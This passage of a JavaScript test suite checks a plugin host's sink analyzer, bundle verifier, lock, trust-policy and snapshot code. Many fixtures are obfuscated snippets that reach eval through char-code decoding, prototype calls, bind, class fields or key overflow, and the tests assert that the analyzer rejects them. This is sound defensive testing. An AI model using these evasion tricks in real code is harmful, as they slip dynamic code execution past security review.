  const protoTaCall = mkGraph({
    'index.js': `
      const b = new Uint8Array(4);
      const tp = Object.getPrototypeOf(new Uint8Array(1));
      tp.set.call(b, [101, 118, 97, 108]);
      const k = new TextDecoder().decode(b);
      globalThis[k]('1');
    `,
  });
  assert.equal(protoTaCall.ok, false, 'Object.getPrototypeOf(new Uint8Array(1)).set.call must taint target TypedArray');

  const objCreateArrProto = mkGraph({
    'index.js': `
      const a = ['safe'];
      const sub = Object.create(Array.prototype);
      sub.push.call(a, 'eval');
      globalThis[a[1]]('1');
    `,
  });
  assert.equal(objCreateArrProto.ok, false, 'Object.create(Array.prototype).push.call must taint target array');

  // 6. Object key overflow (>32 keys) merging into objOverflow fails closed on dynamic lookup
  const manyKeys = Array.from({ length: 40 }, (_, i) => `o.k${i} = 'v${i}';`).join('\n');
  const objOverflow = mkGraph({
    'index.js': `
      const o = {};
      ${manyKeys}
      o.k99 = 'eval';
      const k = getDynKey();
      globalThis[o[k]]('1');
    `,
  });
  assert.equal(objOverflow.ok, false, 'object overflow beyond key limit must taint dynamic lookup');

  // 7. Invalid syntax inside module graph surfaces ERR_BUNDLE_SYNTAX_INVALID cleanly
  const badSyntax = mkGraph({
    'index.js': 'function broken( {',
  });
  assert.equal(badSyntax.ok, false);
});

test('TC-V600-56: remote AST smuggling guards, Set/Map meta-bind, class fields, globalThis overflow, and async lock/snapshot edge guards', async () => {
  const { LOCK_ERROR_CODES } = require('../../src/core/domain-enums');
  const {
    acquireExclusiveLockDetailed,
    acquireExclusiveLockDetailedAsync,
    releaseExclusiveLockAsync,
  } = require('../../src/adapters/fs-lock-atomic');

  // 1. verifyRemoteBundleAst additional smuggling/wrapper rejections
  const arrowRegMod = verifyRemoteBundleAst(
    '(function(){ "use strict"; const rt = globalThis.__EXTENRA_REMOTE_RUNTIME__; const d = Object.freeze({ pluginId: "com.ex.a", registerModules: () => 1 }); rt.registerAddon(d); })();'
  );
  assert.equal(arrowRegMod.ok, false);

  const unresolvedDesc = verifyRemoteBundleAst(
    '(function(){ "use strict"; const rt = globalThis.__EXTENRA_REMOTE_RUNTIME__; const unknownDesc = getExt(); rt.registerAddon(unknownDesc); })();'
  );
  assert.equal(unresolvedDesc.ok, false);

  const badPackedArg = verifyRemoteBundleAst(
    '(function(){ "use strict"; bootRemoteHost(Object.freeze({}), [{ pluginId: "com.ex.p", registerModules: function(){} }]); })();',
    { isHostBundle: true }
  );
  assert.equal(badPackedArg.ok, false);

  const dynRegAssign = verifyRemoteBundleAst(
    '(function(){ "use strict"; const o = {}; o.registerModules = function(){}; })();',
    { isHostBundle: true }
  );
  assert.equal(dynRegAssign.ok, false);

  const missingRegisterCall = verifyRemoteBundleAst(
    '(function(){ "use strict"; const rt = globalThis.__EXTENRA_REMOTE_RUNTIME__; const d = Object.freeze({ pluginId: "com.ex.a", registerModules: function(reg){ reg("index.js", function(){}); } }); })();'
  );
  assert.equal(missingRegisterCall.ok, false);

  // buildAddonUserscript rejects missing manifestPath fail-closed
  assert.throws(
    () => buildAddonUserscript({}),
    /ERR_MANIFEST_PATH_REQUIRED/
  );

  // 2. js-sink-analyzer: Set.prototype.add.bind / Map.prototype.set.call, class expression & PropertyDefinition,
  // globalThis key overflow (>32 keys), string prefix widening in loop, and acorn parse failure after vm pass
  const mkGraph = (files, opts = {}) => {
    const map = new Map();
    for (const [k, src] of Object.entries(files)) {
      map.set(k, { buf: Buffer.from(src, 'utf8') });
    }
    return analyzeModuleGraph(map, 'index.js', { acorn, ...opts });
  };

  const setBindAttack = mkGraph({
    'index.js': `
      const s = new Set(['safe']);
      const adder = Set.prototype.add.bind(s);
      adder('eval');
      for (const item of s) { globalThis[item]('1'); }
    `,
  });
  assert.equal(setBindAttack.ok, false, 'Set.prototype.add.bind must taint Set elements');

  const mapCallAttack = mkGraph({
    'index.js': `
      const m = new Map();
      Map.prototype.set.call(m, 'fn', 'eval');
      globalThis[m.get('fn')]('1');
    `,
  });
  assert.equal(mapCallAttack.ok, false, 'Map.prototype.set.call must taint Map values');

  const classFieldAttack = mkGraph({
    'index.js': `
      const Cls = class NamedCls {
        runner = eval;
      };
      new Cls().runner('1');
    `,
  });
  assert.equal(classFieldAttack.ok, false, 'named class expression PropertyDefinition must be analyzed');

  const globalManyKeys = Array.from({ length: 40 }, (_, i) => `globalThis.g${i} = 'v${i}';`).join('\n');
  const globalOverflow = mkGraph({
    'mod.js': `
      ${globalManyKeys}
      globalThis.g99 = 'eval';
    `,
    'index.js': `
      require('./mod.js');
      const k = getDynKey();
      globalThis[globalThis[k]]('1');
    `,
  });
  assert.equal(globalOverflow.ok, false, 'cross-module globalThis overflow must propagate and fail closed');

  const loopPrefixWidening = mkGraph({
    'index.js': `
      let s = 'prefix_';
      for (let i = 0; i < 6; i += 1) {
        s += 'x';
      }
      module.exports = { s };
    `,
  });
  assert.equal(loopPrefixWidening.ok, true, 'benign loop string prefix widening must converge cleanly');

  const acornFailAfterVm = mkGraph(
    { 'index.js': 'module.exports = { ok: true };' },
    { acorn: { parse() { throw new Error('INJECTED_ACORN_BOOM'); } } }
  );
  assert.equal(acornFailAfterVm.ok, false, 'acorn.parse failure must fail closed');

  // 3. Async lock: release sync-acquired lock via releaseExclusiveLockAsync + ancestor symlink rejection
  const tmpDir = makeTempDir('extenra-v600-56-');
  try {
    const syncLockPath = path.join(tmpDir, 'sync-to-async.lock');
    const syncAcq = acquireExclusiveLockDetailed(syncLockPath, 10000);
    assert.equal(syncAcq.ok, true);
    await releaseExclusiveLockAsync(syncLockPath, syncAcq.token);
    assert.equal(fs.existsSync(syncLockPath), false);

    const subDir = path.join(tmpDir, 'anc', 'nested.lock');
    const ancSymFsp = {
      ...fs.promises,
      lstat: async (p) => {
        if (path.basename(String(p)) === 'anc') {
          return { isSymbolicLink: () => true, isDirectory: () => false, isFile: () => false };
        }
        return fs.promises.lstat(p);
      },
    };
    const ancReject = await acquireExclusiveLockDetailedAsync(subDir, 2000, {
      retryDelaysMs: [],
      fsPromises: ancSymFsp,
    });
    assert.equal(ancReject.ok, false);
    assert.equal(ancReject.code, LOCK_ERROR_CODES.SYMLINK_REJECTED);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-57: analyzer folding/bound-cycle/defineProperty overflow guards, async mainHook integrity/escape/exec faults, and stat-vector exclusion/collision edges', async () => {
  const {
    loadTrustPolicyFileAsync,
    loadVerifiedMainHookModuleAsync,
    snapshotPluginBundleInMemoryAsync,
  } = require('../../src/runtime/main/trust-verifier');
  const {
    computeBundleStatVector,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');

  const mkGraph = (files) => {
    const map = new Map();
    for (const [k, src] of Object.entries(files)) {
      map.set(k, { buf: Buffer.from(src, 'utf8') });
    }
    return analyzeModuleGraph(map, 'index.js', { acorn });
  };

  // 1. Analyzer overflow guards: excessive string union (>16 candidates), deep binary concat, Object.assign/defineProperty dynamic taint, cyclic bound functions
  const manyBranches = Array.from({ length: 24 }, (_, i) => `if (c === ${i}) k = 'v${i}';`).join('\n');
  const strUnionOverflow = mkGraph({
    'index.js': `
      let k = 'safe';
      ${manyBranches}
      k = c === 99 ? 'eval' : k;
      globalThis[k]('1');
    `,
  });
  assert.equal(strUnionOverflow.ok, false, 'const-string union overflow must fail closed on privileged lookup');

  const deepAssign = mkGraph({
    'index.js': `
      const target = {};
      const dynProp = getDynKey();
      Object.defineProperty(target, dynProp, { value: 'eval' });
      globalThis[target[getDynKey2()]]('1');
    `,
  });
  assert.equal(deepAssign.ok, false, 'Object.defineProperty with dynamic key must taint target and fail closed');

  const assignOverflow = mkGraph({
    'index.js': `
      const src = getExternalObj();
      const dst = {};
      Object.assign(dst, src);
      globalThis[dst.fn]('1');
    `,
  });
  assert.equal(assignOverflow.ok, false, 'Object.assign from unresolved source must fail closed');

  const cyclicBound = mkGraph({
    'index.js': `
      function f(a) { return a; }
      let g = f.bind(null, 'a');
      for (let i = 0; i < 6; i += 1) {
        g = g.bind(null, 'b' + i);
      }
      const res = g();
      module.exports = { res };
    `,
  });
  assert.equal(cyclicBound.ok, true, 'benign iterated Function.prototype.bind chain must converge without budget crash');

  const longStrAttack = mkGraph({
    'index.js': `
      const pad = 'a'.repeat(500);
      const s = pad + 'eval';
      globalThis[s.slice(500)]('1');
    `,
  });
  assert.equal(longStrAttack.ok, false, 'over-length string folding overflow must fail closed on privileged lookup');

  // 2. Async trust-verifier fault boundaries: unsafe policy path, manifest integrity mismatch, entry escape, and mainHook exec throw
  const unsafePolicy = await loadTrustPolicyFileAsync('bad\0trust-policy.json');
  assert.equal(unsafePolicy.ok, false);
  assert.equal(unsafePolicy.reason, 'ERR_TRUST_POLICY_READ_FAILED');

  const tmpDir = makeTempDir('extenra-v600-57-');
  try {
    const plugDir = path.join(tmpDir, 'plug');
    const outsideFile = path.join(tmpDir, 'outside.cjs');
    fs.mkdirSync(path.join(plugDir, 'src', 'sub'), { recursive: true });
    fs.mkdirSync(path.join(plugDir, 'src', 'ignored-dir'), { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'src', 'index.js'), 'module.exports = { ok: 1 };\n', 'utf8');
    fs.writeFileSync(path.join(plugDir, 'src', 'sub', 'helper.js'), 'module.exports = 2;\n', 'utf8');
    fs.writeFileSync(path.join(plugDir, 'src', 'ignored-dir', 'skip.js'), 'module.exports = 3;\n', 'utf8');
    fs.writeFileSync(path.join(plugDir, 'hook.cjs'), 'throw new Error("HOOK_INIT_BOOM");\n', 'utf8');
    fs.writeFileSync(outsideFile, 'module.exports = {};\n', 'utf8');

    const snap = await snapshotPluginBundleInMemoryAsync(plugDir);
    const validPolicy = { approved: { 'com.ex.m57': { mainHookBundleSha256: snap.bundleSha256 } } };

    const badIntegrity = await loadVerifiedMainHookModuleAsync(
      path.join(plugDir, 'hook.cjs'),
      plugDir,
      { pluginId: 'com.ex.m57', trustLevel: 'trusted', integrity: { mainHookBundleSha256: '0'.repeat(64) } },
      validPolicy,
      { strictTrustPolicy: true }
    );
    assert.equal(badIntegrity.ok, false);
    assert.equal(badIntegrity.reason, 'ERR_MANIFEST_BUNDLE_INTEGRITY_MISMATCH');

    const escapedEntry = await loadVerifiedMainHookModuleAsync(
      outsideFile,
      plugDir,
      { pluginId: 'com.ex.m57', trustLevel: 'trusted' },
      validPolicy,
      { strictTrustPolicy: true }
    );
    assert.equal(escapedEntry.ok, false);
    assert.equal(escapedEntry.reason, 'ERR_MAIN_HOOK_ESCAPES_PLUGIN_ROOT');

    const execThrow = await loadVerifiedMainHookModuleAsync(
      path.join(plugDir, 'hook.cjs'),
      plugDir,
      { pluginId: 'com.ex.m57', trustLevel: 'trusted' },
      validPolicy,
      { strictTrustPolicy: true }
    );
    assert.equal(execThrow.ok, false);
    assert.equal(execThrow.reason, 'ERR_MAIN_HOOK_COMPILE_OR_EXEC_FAILED');

    // 3. computeBundleStatVector / Async: excludeDirs honored + parity between sync and async
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js', excludeDirs: ['ignored-dir'] };
    const canonPlugDir = typeof fs.realpathSync.native === 'function' ? fs.realpathSync.native(plugDir) : plugDir;
    const svSync = computeBundleStatVector(canonPlugDir, spec);
    const svAsync = await computeBundleStatVectorAsync(canonPlugDir, spec);
    assert.ok(svSync && svAsync);
    assert.equal(svSync.statVector, svAsync.statVector);
    assert.equal(svSync.cacheKey, svAsync.cacheKey);
    assert.equal(svSync.statVector.includes('ignored-dir'), false);

    // Sync stat-vector fails closed on invalid root
    assert.equal(computeBundleStatVector(path.join(tmpDir, 'missing'), spec), null);
    assert.equal(await computeBundleStatVectorAsync(path.join(tmpDir, 'missing'), spec), null);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-58: host-admin trust-policy lock/mode guards, snapshot/stat-vector collision & EACCES fail-closed edges, and analyzer TypedArray/callback-cap bounds', async () => {
  const {
    snapshotRendererBundleInMemory,
    computeBundleStatVector,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const { acquireExclusiveLockDetailed, releaseExclusiveLock } = require('../../src/adapters/fs-lock-atomic');

  const tmpDir = makeTempDir('extenra-v600-58-');
  try {
    // 1. host-admin-service: lock contention on approve/revoke + rendererMode mismatch + no-lock path
    const addonsDir = path.join(tmpDir, 'addons');
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const plugDir = path.join(pluginsRoot, 'com.ex.ha58');
    const trustPolicyPath = path.join(tmpDir, 'trust-policy.json');
    const lockPath = path.join(tmpDir, 'addons.lock');
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.mkdirSync(path.join(plugDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'src', 'index.js'), 'module.exports = { activate() {} };\n', 'utf8');
    fs.writeFileSync(path.join(plugDir, 'hook.cjs'), 'module.exports = { onMainReady() {} };\n', 'utf8');
    const mainOnlyManifest = {
      schemaVersion: 4,
      pluginId: 'com.ex.ha58',
      displayName: 'HA58',
      version: '1.0.0',
      trustLevel: 'trusted',
      capabilities: ['mainHook'],
      compatibility: { minHostVersion: '6.0.0' },
      entry: { mainHookScript: 'hook.cjs' },
    };
    fs.writeFileSync(path.join(addonsDir, 'com.ex.ha58.json'), JSON.stringify(mainOnlyManifest), 'utf8');

    const svcWithLock = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath,
      addonsLockPath: lockPath,
      configJsonPath: path.join(tmpDir, 'config.json'),
    });
    // Expected renderer SHA when addon has rendererMode === 'none' -> ERR_TRUST_POLICY_RENDERER_MODE_MISMATCH
    const modeMismatch = await svcWithLock.approveAddonTrust('com.ex.ha58', {
      expectedRendererBundleSha256: 'a'.repeat(64),
    });
    assert.equal(modeMismatch.ok, false);
    assert.equal(modeMismatch.reason, 'ERR_TRUST_POLICY_RENDERER_MODE_MISMATCH');

    // Busy lock contention fails closed cleanly
    const held = acquireExclusiveLockDetailed(lockPath, 60000);
    assert.equal(held.ok, true);
    try {
      const busyRevoke = await svcWithLock.revokeAddonTrust('com.ex.ha58');
      assert.equal(busyRevoke.ok, false);
      assert.equal(busyRevoke.reason, 'LOCK_BUSY');
    } finally {
      releaseExclusiveLock(lockPath, held.token);
    }

    // Service without addonsLockPath succeeds cleanly via direct serialized write
    const svcNoLock = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath,
      addonsLockPath: null,
      configJsonPath: path.join(tmpDir, 'config.json'),
    });
    const okApprove = await svcNoLock.approveAddonTrust('com.ex.ha58');
    assert.equal(okApprove.ok, true);
    const okRevoke = await svcNoLock.revokeAddonTrust('com.ex.ha58');
    assert.equal(okRevoke.ok, true);

    // 2. snapshotRendererBundleInMemory: trailing dot/space segment rejection + mainHook non-ENOENT realpath failure
    assert.throws(
      () => snapshotRendererBundleInMemory(plugDir, { format: 'cjs', rootDir: 'src ', entryFile: 'index.js' }),
      /ERR_BUNDLE_UNSAFE_PATH/
    );
    const origRealpathSync = fs.realpathSync;
    fs.realpathSync = (p, ...rest) => {
      if (String(p).endsWith('hook.cjs')) {
        const e = new Error('EACCES');
        e.code = 'EACCES';
        throw e;
      }
      return origRealpathSync.call(fs, p, ...rest);
    };
    try {
      assert.throws(
        () =>
          snapshotRendererBundleInMemory(
            plugDir,
            { format: 'cjs', rootDir: 'src', entryFile: 'index.js' },
            { mainHookScript: 'hook.cjs' }
          ),
        /ERR_BUNDLE_SYMLINK_ESCAPE/
      );
    } finally {
      fs.realpathSync = origRealpathSync;
    }

    // computeBundleStatVector / Async: lstat returning null fails closed (returns null)
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };
    const origLstatSync = fs.lstatSync;
    Reflect.set(fs, 'lstatSync', (p, opts) => {
      if (path.basename(String(p)) === 'index.js') {
        const e = new Error('ENOENT');
        e.code = 'ENOENT';
        throw e;
      }
      return origLstatSync.call(fs, p, opts);
    });
    try {
      assert.equal(computeBundleStatVector(plugDir, spec), null);
    } finally {
      Reflect.set(fs, 'lstatSync', origLstatSync);
    }

    const origLstatAsync = fs.promises.lstat;
    fs.promises.lstat = async (p, opts) => {
      if (path.basename(String(p)) === 'index.js') {
        const e = new Error('ENOENT');
        e.code = 'ENOENT';
        throw e;
      }
      return origLstatAsync.call(fs.promises, p, opts);
    };
    try {
      assert.equal(await computeBundleStatVectorAsync(plugDir, spec), null);
    } finally {
      fs.promises.lstat = origLstatAsync;
    }

    // 3. js-sink-analyzer: Uint16Array.prototype.set.call + >20 deferred callback target overflow
    const mkGraph = (files) => {
      const map = new Map();
      for (const [k, src] of Object.entries(files)) {
        map.set(k, { buf: Buffer.from(src, 'utf8') });
      }
      return analyzeModuleGraph(map, 'index.js', { acorn });
    };

    const u16Call = mkGraph({
      'index.js': `
        const b = new Uint16Array(4);
        Uint16Array.prototype.set.call(b, [101, 118, 97, 108]);
        const k = new TextDecoder('utf-16le').decode(b);
        globalThis[k]('1');
      `,
    });
    assert.equal(u16Call.ok, false, 'Uint16Array.prototype.set.call must taint target buffer');

    const manyFns = Array.from({ length: 40 }, (_, i) => `function f${i}() { return '${i === 39 ? 'eval' : `v${i}`}'; }`).join('\n');
    const manyBranches = Array.from({ length: 40 }, (_, i) => `if (c === ${i}) fn = f${i};`).join('\n');
    const fnUnionCap = mkGraph({
      'index.js': `
        ${manyFns}
        let fn = f0;
        ${manyBranches}
        const k = fn();
        globalThis[k]('1');
      `,
    });
    assert.equal(fnUnionCap.ok, false, 'exceeding function-union call target cap must fail closed');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-59: async lifecycle-coordinator/manifest-loader fault paths, delegated status-item isolation, stat-vector case-collision/size guards, and class-static arrow analysis', async () => {
  const { planAddonExecutionAsync } = require('../../src/core/lifecycle-coordinator');
  const { loadRawManifestsFromDirAsync } = require('../../src/adapters/manifest-loader');
  const { createStatusItemRegistry } = require('../../src/runtime/renderer/status-item-registry');
  const { createAddonContextV3 } = require('../../src/runtime/renderer/context-v3');
  const {
    computeBundleStatVector,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');

  const tmpDir = makeTempDir('extenra-v600-59-');
  try {
    // 1. planAddonExecutionAsync: invalid manifest, duplicate pluginId, throwing async isEnabled, disabled plugin, slot conflict
    const mkMan = (pluginId, slotId = null) => ({
      schemaVersion: 4,
      pluginId,
      displayName: pluginId,
      version: '1.0.0',
      capabilities: ['renderer'],
      compatibility: { minHostVersion: '6.0.0' },
      entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' } },
      ...(slotId ? { uiSlots: [{ slot: 'status-bar', slotId }] } : {}),
    });
    const plan = await planAddonExecutionAsync(
      [
        { source: 'bad.json', manifest: { schemaVersion: 3, pluginId: 'com.ex.old' } },
        { source: 'a1.json', manifest: mkMan('com.ex.dup', 'shared-slot') },
        { source: 'a2.json', manifest: mkMan('com.ex.dup') },
        { source: 'b.json', manifest: mkMan('com.ex.disabled') },
        { source: 'c.json', manifest: mkMan('com.ex.throw') },
        { source: 'd.json', manifest: mkMan('com.ex.zconflict', 'shared-slot') },
      ],
      {
        isEnabled: async (pid) => {
          if (pid === 'com.ex.disabled') return false;
          if (pid === 'com.ex.throw') throw new Error('ENABLE_CHECK_BOOM');
          return true;
        },
      }
    );
    assert.equal(plan.active.length, 1);
    assert.equal(plan.active[0].pluginId, 'com.ex.dup');
    assert.equal(plan.disabled.length, 1);
    assert.equal(plan.disabled[0].pluginId, 'com.ex.disabled');
    assert.ok(plan.rejected.some((r) => r.reason === 'ERR_DUPLICATE_PLUGIN_ID'));
    assert.ok(plan.rejected.some((r) => r.reason === 'ERR_LIFECYCLE_ENABLE_CHECK_FAILED'));
    assert.ok(plan.rejected.some((r) => r.pluginId === 'com.ex.zconflict'));

    // 2. loadRawManifestsFromDirAsync: invalid arg, non-dir, unsafe path, malformed JSON
    assert.deepEqual(await loadRawManifestsFromDirAsync(null), []);
    assert.deepEqual(await loadRawManifestsFromDirAsync(path.join(tmpDir, 'bad\0dir')), []);
    const notDirFile = path.join(tmpDir, 'not-a-dir');
    fs.writeFileSync(notDirFile, 'x', 'utf8');
    assert.deepEqual(await loadRawManifestsFromDirAsync(notDirFile), []);
    const manDir = path.join(tmpDir, 'manifests');
    fs.mkdirSync(manDir, { recursive: true });
    fs.writeFileSync(path.join(manDir, 'broken.json'), '{ invalid json', 'utf8');
    fs.writeFileSync(path.join(manDir, 'readme.txt'), 'ignore', 'utf8');
    const loadedMans = await loadRawManifestsFromDirAsync(manDir);
    assert.equal(loadedMans.length, 1);
    assert.equal(loadedMans[0].manifest, null);
    assert.ok(typeof loadedMans[0].parseError === 'string');

    // 3. status-item-registry delegated service fault isolation (register, update, unregister, syncDelegation)
    const statusErrs = [];
    const fakeServiceBus = {
      getInternalService: (name) =>
        name === 'host.statusbar'
          ? {
              impl: {
                registerItem: () => ({
                  update: () => { throw new Error('DELEGATE_HANDLE_UPDATE_BOOM'); },
                  dispose: () => { throw new Error('DELEGATE_HANDLE_DISPOSE_BOOM'); },
                }),
                updateItem: () => { throw new Error('DELEGATE_SVC_UPDATE_BOOM'); },
                unregisterItem: () => { throw new Error('DELEGATE_SVC_UNREG_BOOM'); },
              },
            }
          : null,
    };
    const delReg = createStatusItemRegistry(
      { createElement: () => ({ setAttribute() {}, appendChild() {} }) },
      {},
      { serviceBus: fakeServiceBus, onError: (ctxName) => statusErrs.push(ctxName) }
    );
    const h = delReg.registerStatusItem('com.ex.d59', { id: 'it1', label: 'A', onClick: () => {} });
    h.update({ label: 'B' });
    delReg.disposePlugin('com.ex.d59');
    assert.ok(statusErrs.some((c) => c.startsWith('delegate_handle_update_failed:')));
    assert.ok(statusErrs.some((c) => c.startsWith('delegate_service_update_failed:')));

    const boomRegBus = {
      getInternalService: () => ({
        impl: { registerItem: () => { throw new Error('DELEGATE_REG_BOOM'); } },
      }),
    };
    const delReg2 = createStatusItemRegistry(
      { createElement: () => ({ setAttribute() {}, appendChild() {} }) },
      {},
      { serviceBus: boomRegBus, onError: (ctxName) => statusErrs.push(ctxName) }
    );
    delReg2.registerStatusItem('com.ex.d59b', { id: 'it2', label: 'A', onClick: () => {} });
    delReg2.syncDelegation();
    assert.ok(statusErrs.some((c) => c.startsWith('delegate_initial_register_failed:')));

    // 4. context-v3: onDomReady cleanup throw + net.fetch abort bridge failure isolation
    const disposers = [];
    const fakeDoc59 = {
      readyState: 'loading',
      head: { querySelector: () => null, appendChild() {} },
      body: { appendChild() {} },
      createElement: () => ({ setAttribute() {}, appendChild() {}, style: {} }),
      addEventListener() {},
      removeEventListener() {},
    };
    const ctx59 = createAddonContextV3({
      pluginMeta: {
        pluginId: 'com.ex.c59',
        trustLevel: 'trusted',
        capabilities: ['renderer', 'net'],
        permissions: { net: { httpsHosts: ['example.com'] } },
      },
      doc: fakeDoc59,
      win: {},
      hostBridge: {
        netFetch: () => new Promise(() => {}),
        abortNetFetch: () => { throw new Error('NET_ABORT_BRIDGE_BOOM'); },
      },
      storageV3: createStorageV3(null, {}),
      themeAndI18n: {
        getSnapshot: () => ({ mode: 'dark', locale: 'en' }),
        buildTokenCss: () => { throw new Error('THEME_CSS_BOOM'); },
        createThemeHandle: () => ({ onDidChange: () => { throw new Error('THEME_ON_BOOM'); } }),
        createI18nHandle: () => ({ t: (k) => k }),
      },
      addDisposer: (fn) => disposers.push(fn),
      addManagedListener: () => () => { throw new Error('DOM_READY_CLEANUP_BOOM'); },
      assertActive: () => {},
    });
    const domReadyP = ctx59.lifecycle.whenDomReady();
    let abortCb = null;
    const customSignal = {
      aborted: false,
      addEventListener: (_ev, cb) => { abortCb = cb; },
      removeEventListener: () => { throw new Error('REMOVE_ABORT_BOOM'); },
    };
    const fetchP = ctx59.net.fetch('https://example.com/test', { signal: customSignal });
    if (typeof abortCb === 'function') abortCb();
    const abortRes = await fetchP;
    assert.equal(abortRes.ok, false);
    assert.equal(abortRes.aborted, true);
    for (const d of disposers) d();
    assert.equal(await domReadyP, false);

    // 5. computeBundleStatVector / Async: nested directory case collision fails closed (returns null)
    const plug59 = path.join(tmpDir, 'plug59');
    fs.mkdirSync(path.join(plug59, 'src', 'Sub'), { recursive: true });
    fs.writeFileSync(path.join(plug59, 'src', 'index.js'), 'module.exports = 1;\n', 'utf8');
    fs.writeFileSync(path.join(plug59, 'src', 'Sub', 'a.js'), 'module.exports = 2;\n', 'utf8');
    const spec59 = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };
    const origReaddirSync = fs.readdirSync;
    fs.readdirSync = (p, opts) => {
      if (path.basename(String(p)) === 'src') {
        return [
          { name: 'Sub', isSymbolicLink: () => false },
          { name: 'sub', isSymbolicLink: () => false },
          { name: 'index.js', isSymbolicLink: () => false },
        ];
      }
      return origReaddirSync.call(fs, p, opts);
    };
    try {
      assert.equal(computeBundleStatVector(plug59, spec59), null);
    } finally {
      fs.readdirSync = origReaddirSync;
    }

    const origReaddirAsync = fs.promises.readdir;
    fs.promises.readdir = async (p, opts) => {
      if (path.basename(String(p)) === 'src') {
        return [
          { name: 'Sub', isSymbolicLink: () => false },
          { name: 'sub', isSymbolicLink: () => false },
          { name: 'index.js', isSymbolicLink: () => false },
        ];
      }
      return origReaddirAsync.call(fs.promises, p, opts);
    };
    try {
      assert.equal(await computeBundleStatVectorAsync(plug59, spec59), null);
    } finally {
      fs.promises.readdir = origReaddirAsync;
    }

    // 6. js-sink-analyzer: class static arrow method binding + Object.defineProperties + RegExp dynamic flags
    const mkGraph = (files) => {
      const map = new Map();
      for (const [k, src] of Object.entries(files)) {
        map.set(k, { buf: Buffer.from(src, 'utf8') });
      }
      return analyzeModuleGraph(map, 'index.js', { acorn });
    };
    const classStaticArrow = mkGraph({
      'index.js': `
        class Holder {
          static key = 'eval';
          static getKey = () => this.key;
        }
        globalThis[Holder.getKey()]('1');
      `,
    });
    assert.equal(classStaticArrow.ok, false, 'class static arrow lexical this must resolve static field sink');

    const definePropsAttack = mkGraph({
      'index.js': `
        const o = {};
        Object.defineProperties(o, { fn: { value: 'eval' } });
        globalThis[o.fn]('1');
      `,
    });
    assert.equal(definePropsAttack.ok, false, 'Object.defineProperties must propagate property value to sink check');

    const dynRegexFlag = mkGraph({
      'index.js': `
        const r = new RegExp('foo', 'g');
        const out = 'foo'.replace(r, () => 'eval');
        globalThis[out]('1');
      `,
    });
    assert.equal(dynRegexFlag.ok, false, 'new RegExp(pat, flags) replace callback must propagate return sink');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-60: async lock corrupted-owner/rm/unlink fault recovery, async config-reader/config-bridge/net-broker/portal-arbiter boundaries, and analyzer deep-call/Promise/replaceAll guards', async () => {
  const { LOCK_ERROR_CODES } = require('../../src/core/domain-enums');
  const {
    acquireExclusiveLockDetailedAsync,
    releaseExclusiveLockAsync,
  } = require('../../src/adapters/fs-lock-atomic');
  const { isPluginEnabledInConfigAsync } = require('../../src/adapters/config-reader');
  const { createPortalArbiter } = require('../../src/runtime/main/portal-arbiter');

  const tmpDir = makeTempDir('extenra-v600-60-');
  try {
    // 1. fs-lock-atomic async fault paths: corrupted owner.json, rm/unlink/rmdir failures during reclaim & release
    const staleRmFailLock = path.join(tmpDir, 'stale-rm-fail.lock');
    fs.mkdirSync(staleRmFailLock);
    fs.writeFileSync(path.join(staleRmFailLock, 'owner.json'), '{not-json', 'utf8');
    const past = new Date(Date.now() - 120000);
    fs.utimesSync(path.join(staleRmFailLock, 'owner.json'), past, past);
    fs.utimesSync(staleRmFailLock, past, past);
    const faultFsp = {
      ...fs.promises,
      rm: async () => { throw new Error('EPERM_RM'); },
      unlink: async () => { throw new Error('EPERM_UNLINK'); },
      rmdir: async () => { throw new Error('EPERM_RMDIR'); },
    };
    const acqReclaimed = await acquireExclusiveLockDetailedAsync(staleRmFailLock, 2000, {
      retryDelaysMs: [],
      fsPromises: faultFsp,
    });
    assert.equal(acqReclaimed.ok, true);
    // Release tolerates unlink/rmdir errors without throwing
    await releaseExclusiveLockAsync(staleRmFailLock, acqReclaimed.token);

    // Exhausted retry loop after rename contention on stale dir returns LOCK_BUSY
    const busyRenameLock = path.join(tmpDir, 'busy-rename.lock');
    fs.mkdirSync(busyRenameLock);
    fs.utimesSync(busyRenameLock, past, past);
    const renameFailFsp = {
      ...fs.promises,
      lstat: async (p, opts) => {
        if (path.basename(String(p)) === 'owner.json') throw new Error('EACCES');
        return fs.promises.lstat(p, opts);
      },
      rename: async () => { throw new Error('EBUSY'); },
    };
    const busyRes = await acquireExclusiveLockDetailedAsync(busyRenameLock, 2000, {
      retryDelaysMs: [],
      fsPromises: renameFailFsp,
    });
    assert.equal(busyRes.ok, false);
    assert.equal(busyRes.code, LOCK_ERROR_CODES.LOCK_BUSY);

    // 2. isPluginEnabledInConfigAsync: corrupted JSON fails closed, invalid arg types fail closed
    const badCfgPath = path.join(tmpDir, 'bad-config.json');
    fs.writeFileSync(badCfgPath, '{corrupted', 'utf8');
    assert.equal(await isPluginEnabledInConfigAsync(badCfgPath, 'com.ex.a'), false);
    assert.equal(await isPluginEnabledInConfigAsync(12345, 'com.ex.a'), false);
    assert.equal(await isPluginEnabledInConfigAsync(null, 'com.ex.a'), true);
    assert.equal(await isPluginEnabledInConfigAsync(badCfgPath, ''), false);

    // 3. portal-arbiter: webContents without .once() falls back to .on('destroyed') and releases state cleanly
    const listeners = new Map();
    let removedCount = 0;
    const fakeWc = {
      id: 9001,
      isDestroyed: () => false,
      on: (ev, cb) => listeners.set(ev, cb),
      removeListener: () => { removedCount += 1; },
    };
    const arbiter = createPortalArbiter();
